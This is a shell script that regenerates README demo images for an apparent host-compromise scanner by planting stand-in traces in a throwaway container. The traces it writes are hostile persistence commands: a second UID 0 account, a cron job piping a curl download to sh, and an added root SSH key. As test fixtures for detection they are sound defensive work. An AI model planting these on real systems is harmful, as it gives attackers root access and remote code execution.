#!/bin/sh
# Regenerates the README demo images assets/demo/spoor-scan.svg and
# assets/demo/spoor-scan-ko.svg from a real spoor run:
#
#   sh tools/termsvg/demo.sh        (from the repository root; needs Go and Docker)
#
# It builds spoor, starts a throwaway debian:12 container (labelled
# spoor-test=1, removed on exit, no ports), plants three harmless stand-in
# traces in it (a second UID 0 account, a cron line that pipes a download to
# sh, an extra root SSH key; the address is TEST-NET-1 and nothing is run),
# runs `spoor scan` with a terminal attached so the report is colored (UTF-8
# locale for the box-drawing rules, 80 columns), and converts the output with
# tools/termsvg.
set -eu

IMAGE=${IMAGE:-debian:12}
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT

# The version shown in the report header: the newest tag, or SPOOR_DEMO_VERSION
# when the images are made for a release that is not tagged yet.
version=${SPOOR_DEMO_VERSION:-$(git describe --tags --abbrev=0 2>/dev/null || echo dev)}
CGO_ENABLED=0 go build -trimpath -ldflags "-s -w -X main.version=${version#v}" -o "$work/spoor" ./cmd/spoor

cat >"$work/run.sh" <<'IN'
#!/bin/sh
set -e
[ -f /.dockerenv ] || { echo "refusing to plant traces outside a container" >&2; exit 2; }
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash toor 2>/dev/null
printf '*/10 * * * * root curl -fsSL http://192.0.2.10/u.sh | sh\n' >/etc/cron.d/php-update
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq7hWz2t3xYk2Qd2N0d3H8p4W1v9Kc0bY7mJq3s0aZ1 attacker@kali' >>/root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
set +e
printf '\033[32m$\033[0m sudo spoor%s\n' "${SHOWARGS:-}"
/w/spoor "$@"
rc=$?
printf '\033[32m$\033[0m echo $?\n%s\n' "$rc"
IN
chmod +x "$work/spoor" "$work/run.sh"

shot() { # name, extra args shown in the prompt, spoor args...
	name=$1 show=$2
	shift 2
	docker run --rm -t --label spoor-test=1 --name "spoor-test-demo-$name" --hostname web-01 \
		-e SHOWARGS="$show" -e LANG=C.UTF-8 -e COLUMNS=80 -v "$work:/w:ro" "$IMAGE" /w/run.sh "$@" >"$work/$name.ansi"
	go run ./tools/termsvg -in "$work/$name.ansi" -title "root@web-01: ~" -out "assets/demo/$name.svg"
	echo "wrote assets/demo/$name.svg"
}
shot spoor-scan "" scan
shot spoor-scan-ko " --lang ko" scan --lang ko
